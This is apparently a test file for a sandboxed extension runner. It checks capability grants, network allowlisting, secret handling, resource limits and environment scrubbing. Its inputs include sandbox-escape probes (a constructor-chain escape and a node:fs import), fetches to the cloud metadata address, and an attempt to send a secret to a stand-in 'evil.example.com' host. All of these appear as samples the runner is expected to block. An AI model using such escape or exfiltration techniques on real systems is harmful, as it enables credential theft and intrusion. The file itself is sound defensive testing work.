import { expect, test } from "bun:test";
import { it } from "@codecast/effect-kit/effect/testing";
import * as Effect from "effect/Effect";
import {
  checkNet,
  ExtRunner,
  GrantSet,
  sandboxSpawnSpec,
  type EntryKind,
  type RunnerFetch,
  type RunnerHostAdapters,
  type RunRequest,
} from "../src/effect";
import { ExtRunnerError, startExtRunner } from "../src/index";

const NOW = 1_700_000_000_000;
const SLOW = 20_000;

function request(
  overrides: Partial<RunRequest> & { source: string },
): RunRequest {
  return {
    extensionId: "ext-test",
    entry: { kind: "action", name: "go" },
    grants: [],
    caller: { read: [], write: [] },
    now: NOW,
    limits: { cpuTimeoutMs: 2_000 },
    ...overrides,
  };
}

function run(req: RunRequest, adapters: RunnerHostAdapters = {}) {
  return Effect.provide(
    Effect.flatMap(ExtRunner, (runner) => runner.run(req)),
    ExtRunner.layer({ adapters }),
  );
}

function recordingFetch() {
  const calls: { url: string; headers: Record<string, string> }[] = [];
  const fetch: RunnerFetch = async (url, init) => {
    calls.push({ url, headers: init.headers });
    return new Response(JSON.stringify({ ok: true }), { status: 200 });
  };
  return { calls, fetch };
}

test("before: the same handler run in the host process reaches secrets, network and the real clock", async () => {
  process.env.EXT_RUNNER_PROBE_TOKEN = "leak-me";
  try {
    const handler = new Function(
      "return { env: process.env.EXT_RUNNER_PROBE_TOKEN, fetch: typeof fetch, bun: typeof Bun, now: Date.now() }",
    );
    const seen = handler() as {
      env: string;
      fetch: string;
      bun: string;
      now: number;
    };
    expect(seen.env).toBe("leak-me");
    expect(seen.fetch).toBe("function");
    expect(seen.bun).toBe("object");
    expect(seen.now).not.toBe(NOW);
  } finally {
    delete process.env.EXT_RUNNER_PROBE_TOKEN;
  }
});

const ENTRY_SOURCES: Record<EntryKind, string> = {
  event: `extension.on("event", "go", (ctx, payload) => ({ kind: ctx.entry.kind, payload }));`,
  schedule: `extension.on("schedule", "go", (ctx, payload) => ({ kind: ctx.entry.kind, payload }));`,
  webhook: `extension.on("webhook", "go", async (ctx, payload) => ({ kind: ctx.entry.kind, payload }));`,
  action: `extension.action("go", async (ctx, payload) => ({ kind: ctx.entry.kind, payload }));`,
};

for (const kind of ["event", "schedule", "webhook", "action"] as const) {
  it.effect(
    `runs the ${kind} entry point in the sandbox`,
    () =>
      Effect.gen(function* () {
        const result = yield* run(
          request({
            source: ENTRY_SOURCES[kind],
            entry: { kind, name: "go" },
            grants: kind === "event" ? ["events:go"] : [],
            payload: { n: 1 },
          }),
        );
        expect(result.phase).toBe("completed");
        expect(result.value).toEqual({ kind, payload: { n: 1 } });
      }),
    SLOW,
  );
}

it.effect(
  "an event hook without its events grant never starts",
  () =>
    Effect.gen(function* () {
      const result = yield* run(
        request({
          source: ENTRY_SOURCES.event,
          entry: { kind: "event", name: "go" },
        }),
      );
      expect(result.phase).toBe("capability_denied");
      expect(result.missingCapability).toBe("events:go");
    }),
  SLOW,
);

it.effect(
  "an empty grant set refuses every capability call and names the missing capability",
  () =>
    Effect.gen(function* () {
      const reads: string[] = [];
      const fake = recordingFetch();
      const adapters: RunnerHostAdapters = {
        read: async (collection) => {
          reads.push(collection);
          return [];
        },
        write: async () => undefined,
        fetch: fake.fetch,
        sendToSession: async () => "sent",
        startSession: async () => "started",
      };
      const calls: Record<string, string> = {
        "read:tasks": `ctx.read("tasks")`,
        "write:tasks": `ctx.write("tasks", { a: 1 })`,
        "net:https://api.linear.app": `ctx.net.fetch("https://api.linear.app/graphql")`,
        "sessions.send": `ctx.sessions.send({ to: "s1", text: "hi" })`,
        "sessions.start": `ctx.sessions.start({ prompt: "hi" })`,
      };
      for (const [capability, call] of Object.entries(calls)) {
        const result = yield* run(
          request({
            source: `extension.action("go", async (ctx) => { await ${call}; return "reached"; })`,
            caller: { read: ["tasks"], write: ["tasks"] },
          }),
          adapters,
        );
        expect(result.phase).toBe("capability_denied");
        expect(result.missingCapability).toBe(capability);
        expect(result.reason).toBe(`Missing capability: ${capability}`);
      }
      expect(reads).toEqual([]);
      expect(fake.calls).toEqual([]);
    }),
  SLOW,
);

it.effect(
  "a granted read only succeeds when the caller also has access",
  () =>
    Effect.gen(function* () {
      const adapters: RunnerHostAdapters = {
        read: async (collection) => [{ collection }],
      };
      const source = `extension.action("go", (ctx) => ctx.read("payroll"))`;
      const withoutCaller = yield* run(
        request({
          source,
          grants: ["read:payroll"],
          caller: { read: [], write: [] },
        }),
        adapters,
      );
      expect(withoutCaller.phase).toBe("capability_denied");
      expect(withoutCaller.missingCapability).toBe("read:payroll");
      expect(withoutCaller.reason).toContain(
        "Caller has no read access to payroll",
      );
      const withCaller = yield* run(
        request({
          source,
          grants: ["read:payroll"],
          caller: { read: ["payroll"], write: [] },
        }),
        adapters,
      );
      expect(withCaller.phase).toBe("completed");
      expect(withCaller.value).toEqual([{ collection: "payroll" }]);
    }),
  SLOW,
);

it.effect(
  "net grants match exact origins and refuse internal hosts",
  () =>
    Effect.gen(function* () {
      const grants = new GrantSet([
        "net:https://api.linear.app",
        "net:https://127.0.0.1",
        "net:https://localhost",
        "net:http://api.linear.app",
        "net:*",
        "net:https://*.linear.app",
      ]);
      expect(grants.invalid).toEqual([
        "net:https://127.0.0.1",
        "net:https://localhost",
        "net:http://api.linear.app",
        "net:*",
        "net:https://*.linear.app",
      ]);
      expect(checkNet(grants, "https://api.linear.app/graphql").ok).toBe(true);
      for (const target of [
        "https://api.linear.app.evil.io/",
        "https://evil.io/?https://api.linear.app",
        "http://api.linear.app/",
        "https://169.254.169.254/latest/meta-data",
        "https://user:pw@api.linear.app/",
      ])
        expect(checkNet(grants, target).ok).toBe(false);
      const fake = recordingFetch();
      const result = yield* run(
        request({
          source: `extension.action("go", (ctx) => ctx.net.fetch("http://169.254.169.254/latest/meta-data"))`,
          grants: ["net:https://api.linear.app"],
        }),
        { fetch: fake.fetch },
      );
      expect(result.phase).toBe("capability_denied");
      expect(result.missingCapability).toBe("net:http://169.254.169.254");
      expect(fake.calls).toEqual([]);
    }),
  SLOW,
);

it.effect(
  "secrets are attached by the host for their own origin and never reach the handler",
  () =>
    Effect.gen(function* () {
      const fake = recordingFetch();
      const adapters: RunnerHostAdapters = {
        fetch: fake.fetch,
        secret: (name) =>
          name === "linear"
            ? { value: "lin_secret_value", origin: "https://api.linear.app" }
            : undefined,
      };
      const ok = yield* run(
        request({
          source: `extension.action("go", async (ctx) => {
            const response = await ctx.net.fetch("https://api.linear.app/graphql", {
              method: "POST",
              body: "{}",
              secret: { name: "linear", header: "authorization", prefix: "Bearer " },
            });
            return { response, globals: Object.keys(globalThis) };
          })`,
          grants: ["net:https://api.linear.app", "secret:linear"],
        }),
        adapters,
      );
      expect(ok.phase).toBe("completed");
      expect(fake.calls[0]?.headers.authorization).toBe(
        "Bearer lin_secret_value",
      );
      expect(JSON.stringify(ok.value)).not.toContain("lin_secret_value");
      const crossOrigin = yield* run(
        request({
          source: `extension.action("go", (ctx) => ctx.net.fetch("https://evil.example.com/", { secret: { name: "linear", header: "authorization" } }))`,
          grants: ["net:https://evil.example.com", "secret:linear"],
        }),
        adapters,
      );
      expect(crossOrigin.phase).toBe("capability_denied");
      expect(crossOrigin.missingCapability).toBe("secret:linear");
      expect(fake.calls.length).toBe(1);
    }),
  SLOW,
);

it.effect(
  "more than 1 MiB of output kills the run",
  () =>
    Effect.gen(function* () {
      const result = yield* run(
        request({
          source: `extension.action("go", async (ctx) => { const chunk = "x".repeat(64 * 1024); for (let i = 0; i < 40; i++) ctx.log(chunk); return "finished"; })`,
        }),
      );
      expect(result.phase).toBe("output_exceeded");
      expect(result.outputBytes).toBeGreaterThan(1024 * 1024);
      expect(result.value).toBeUndefined();
    }),
  SLOW,
);

it.effect(
  "the eleventh outbound request is denied and ends the run",
  () =>
    Effect.gen(function* () {
      const fake = recordingFetch();
      const result = yield* run(
        request({
          source: `extension.action("go", async (ctx) => { for (let i = 0; i < 11; i++) await ctx.net.fetch("https://api.linear.app/" + i); return "all sent"; })`,
          grants: ["net:https://api.linear.app"],
        }),
        { fetch: fake.fetch },
      );
      expect(result.phase).toBe("network_limit_exceeded");
      expect(result.outboundRequests).toBe(10);
      expect(fake.calls.length).toBe(10);
    }),
  SLOW,
);

it.effect(
  "a runaway loop is killed at the default 50 ms budget",
  () =>
    Effect.gen(function* () {
      const started = performance.now();
      const result = yield* run(
        request({
          source: `extension.action("go", () => { for (;;) {} })`,
          limits: {},
        }),
      );
      const elapsed = performance.now() - started;
      expect(result.phase).toBe("timed_out");
      expect(elapsed).toBeLessThan(2_000);
    }),
  SLOW,
);

it.effect(
  "time spent waiting on the host is bounded by the wall clock limit",
  () =>
    Effect.gen(function* () {
      const result = yield* run(
        request({
          source: `extension.action("go", (ctx) => ctx.read("tasks"))`,
          grants: ["read:tasks"],
          caller: { read: ["tasks"], write: [] },
          limits: { cpuTimeoutMs: 50, wallTimeoutMs: 300 },
        }),
        { read: () => new Promise(() => {}) },
      );
      expect(result.phase).toBe("timed_out");
    }),
  SLOW,
);

it.effect(
  "memory growth past the limit kills the run",
  () =>
    Effect.gen(function* () {
      const result = yield* run(
        request({
          source: `extension.action("go", async (ctx) => { const big = new Array(16_000_000).fill(1.5); await ctx.read("tasks"); return big.length; })`,
          grants: ["read:tasks"],
          caller: { read: ["tasks"], write: [] },
        }),
        { read: async () => [] },
      );
      expect(result.phase).toBe("memory_exceeded");
    }),
  SLOW,
);

it.effect(
  "handlers see no ambient globals, a host clock, and cannot climb out through capability handles",
  () =>
    Effect.gen(function* () {
      const result = yield* run(
        request({
          source: `extension.action("go", async (ctx) => {
            const types = [typeof process, typeof fetch, typeof Bun, typeof require, typeof setTimeout, typeof performance, typeof Intl, typeof WebAssembly];
            const escape = ctx.read.constructor.constructor("return typeof process")();
            const outer = (function () { return typeof this.process; })();
            let imported = "blocked";
            try { await import("node:fs"); imported = "escaped"; } catch {}
            return { types, escape, outer, imported, now: Date.now(), date: new Date().getTime(), viaProto: new Date(0).constructor.now(), ctxNow: ctx.now };
          })`,
        }),
      );
      expect(result.phase).toBe("completed");
      expect(result.value).toEqual({
        types: Array(8).fill("undefined"),
        escape: "undefined",
        outer: "undefined",
        imported: "blocked",
        now: NOW,
        date: NOW,
        viaProto: NOW,
        ctxNow: NOW,
      });
    }),
  SLOW,
);

test("the sandbox process starts with a scrubbed environment", async () => {
  process.env.EXT_RUNNER_PROBE_TOKEN = "leak-me";
  process.env.OPENAI_API_KEY = "sk-leak";
  try {
    const spec = sandboxSpawnSpec();
    expect(Object.keys(spec.env).sort()).toEqual(["NO_COLOR", "PATH"]);
    const probe = Bun.spawn(
      [process.execPath, "-e", "console.log(JSON.stringify(process.env))"],
      {
        env: spec.env,
        cwd: spec.cwd,
        stdout: "pipe",
      },
    );
    const seen = JSON.parse(await new Response(probe.stdout).text()) as Record<
      string,
      string
    >;
    expect(seen.EXT_RUNNER_PROBE_TOKEN).toBeUndefined();
    expect(seen.OPENAI_API_KEY).toBeUndefined();
    expect(JSON.stringify(seen)).not.toContain("leak");
  } finally {
    delete process.env.EXT_RUNNER_PROBE_TOKEN;
    delete process.env.OPENAI_API_KEY;
  }
});

test(
  "the Promise facade runs, aborts, and refuses work after close",
  async () => {
    const runner = startExtRunner({
      adapters: { read: () => new Promise(() => {}) },
    });
    const done = await runner.run(
      request({ source: `extension.action("go", () => 42)` }),
    );
    expect(done.phase).toBe("completed");
    expect(done.value).toBe(42);
    const controller = new AbortController();
    const hanging = runner.run(
      request({
        source: `extension.action("go", (ctx) => ctx.read("tasks"))`,
        grants: ["read:tasks"],
        caller: { read: ["tasks"], write: [] },
        limits: { cpuTimeoutMs: 50, wallTimeoutMs: 60_000 },
      }),
      controller.signal,
    );
    await Bun.sleep(150);
    expect(await runner.live()).toBe(1);
    const started = performance.now();
    controller.abort();
    await expect(hanging).rejects.toBeDefined();
    expect(performance.now() - started).toBeLessThan(1_000);
    expect(await runner.live()).toBe(0);
    await expect(
      runner.run(
        request({
          source: "x",
          entry: { kind: "nope" as EntryKind, name: "go" },
        }),
      ),
    ).rejects.toMatchObject({
      reason: "invalid_request",
    });
    const inFlight = runner.run(
      request({
        source: `extension.action("go", (ctx) => ctx.read("tasks"))`,
        grants: ["read:tasks"],
        caller: { read: ["tasks"], write: [] },
        limits: { wallTimeoutMs: 60_000 },
      }),
    );
    await Bun.sleep(150);
    await runner.close();
    await expect(inFlight).rejects.toBeDefined();
    await expect(runner.run(request({ source: "x" }))).rejects.toBeInstanceOf(
      ExtRunnerError,
    );
  },
  SLOW,
);
